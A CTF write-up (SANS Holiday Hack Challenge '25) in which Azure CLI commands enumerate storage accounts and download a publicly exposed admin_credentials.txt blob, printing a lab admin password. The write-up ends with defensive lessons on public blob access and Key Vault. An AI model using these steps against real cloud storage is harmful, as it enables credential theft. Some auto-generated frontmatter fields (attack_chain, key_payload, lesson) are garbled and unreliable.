---
title: "Azure Secret"
contest: "Unknown CTF"
year: "2025"
difficulty: "medium"
vuln_type: "reverse_vm"
tags:
  - "Cloud"
  - "Azure"
  - "Enumeration"
attack_chain: "az account show | less → az storage account list | less → [Introduction](#introduction)"
key_payload: "|"
one_liner: "Azure Secret"
lesson: "](#lessons%20learned)
8. [References](#References)"
quality: "medium"
full_path: "Unknown CTF-Azure Secret.full.md"
meta_path: "Unknown CTF-Azure Secret.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Azure Secret"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/JoeLipinski/CTF-Writeups/blob/main/markdown/SANS Holiday Hack Challenge '25/Azure Secret.md"
wp_author: "JoeLipinski"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（JoeLipinski-CTF）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: JoeLipinski-CTF"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Azure Secret

> **Platform Name**: SANs Holiday Hack Challenge '25
> **Category**: #Cloud, #Azure, #Enumeration
> **Author**: Joe Lipinski
---
## Table of Contents
1. [Introduction](#introduction)
2. [Setup](#Setup)
3. [Reconnaissance](#reconnaissance)
4. [Enumeration](#enumeration)
5. [Exploitation](#exploitation)
6. [Post-Exploitation/Flag](#Post-Exploitation/Flag)
7. [Lessons Learned](#lessons%20learned)
8. [References](#References)

---
## Introduction

**Objective:**
Enumerate an Azure environment to discover a misconfigured public blob storage container and retrieve sensitive credentials stored within it.

**Description:**
The challenge provides access to an Azure CLI session. The goal is to enumerate the environment — accounts, storage accounts, and blob containers — to find and exfiltrate a file containing credentials from a publicly accessible blob container.

---
## Setup
- **Operating System:** Kali
- **Tools Used:** #AzureCLI

---
## Reconnaissance

### Enumerate Current Account
Identify the current user context before proceeding.

```bash
az account show | less
```

**Findings:**
- **Account**: `theneighborhood@theneighborhood.invalid`
- **Subscription**: `theneighborhood-sub`
- **Tenant ID**: `90a38eda-4006-4dd5-924c-6ca55cacc14d`

---
## Enumeration

### List Storage Accounts
```bash
az storage account list | less
```

This returns a storage account named `neighborhood2` in `theneighborhood-rg1`. Notably, `allowBlobPublicAccess` is set to `true` and `minimumTlsVersion` is `TLS1_0` — both security misconfigurations.

### List Storage Containers
```bash
az storage container list --account-name neighborhood2
```

**Interesting Discoveries:**
- **`public`**: `publicAccess: Blob` — publicly accessible
- **`private`**: `publicAccess: null` — private

### List Blobs in the Public Container
```bash
az storage blob list --account-name neighborhood2 --container-name public | less
```

**Interesting Discoveries:**
- **`admin_credentials.txt`**: Contains a note "admins only" — high-value target

---
## Exploitation

### Download the Credential File
```bash
az storage blob download --account-name neighborhood2 --container-name public --name "admin_credentials.txt" --file /dev/stdout | less
```

The file is publicly readable with no authentication due to `allowBlobPublicAccess: true`. It contains plaintext credentials for Azure Portal, Windows Server, SQL Server, Active Directory, Exchange, VMware, network switches, firewalls, backup servers, monitoring, SharePoint, and Git.

---
## Post-Exploitation/Flag

### Capturing the Flag

The flag is the content of `admin_credentials.txt`, which reveals the full credential set. The Azure Portal admin credential is:

```
User: azureadmin
Pass: AzUR3!P@ssw0rd#2025
```

> [!success] Flag
> `admin_credentials.txt` retrieved — Azure admin credentials exposed via public blob access

---
## Lessons Learned

- **`allowBlobPublicAccess: true` is dangerous**: Any blob in a public container is readable by anyone on the internet without authentication. This setting should be disabled at the storage account level unless explicitly required.
- **Minimum TLS version matters**: `TLS1_0` exposes connections to known downgrade attacks. Always enforce `TLS1_2` or higher.
- **Sensitive files don't belong in blob storage**: Credential files should be stored in Azure Key Vault, not flat files in storage containers — regardless of access settings.
- **`az storage account list` as a recon step**: Listing storage accounts and inspecting their properties is an early, low-noise enumeration step that can surface misconfigurations quickly.

---
## References
- [Azure Storage public access overview – Microsoft Docs](https://learn.microsoft.com/en-us/azure/storage/blobs/anonymous-read-access-overview)
- [Azure CLI `az storage` reference](https://learn.microsoft.com/en-us/cli/azure/storage)
- [Azure Key Vault – Microsoft Docs](https://learn.microsoft.com/en-us/azure/key-vault/general/overview)
- [MITRE ATT&CK T1530 – Data from Cloud Storage](https://attack.mitre.org/techniques/T1530/)

---
**Disclaimer**
This write-up is for educational purposes only. Always obtain proper authorization before testing or exploiting any system.
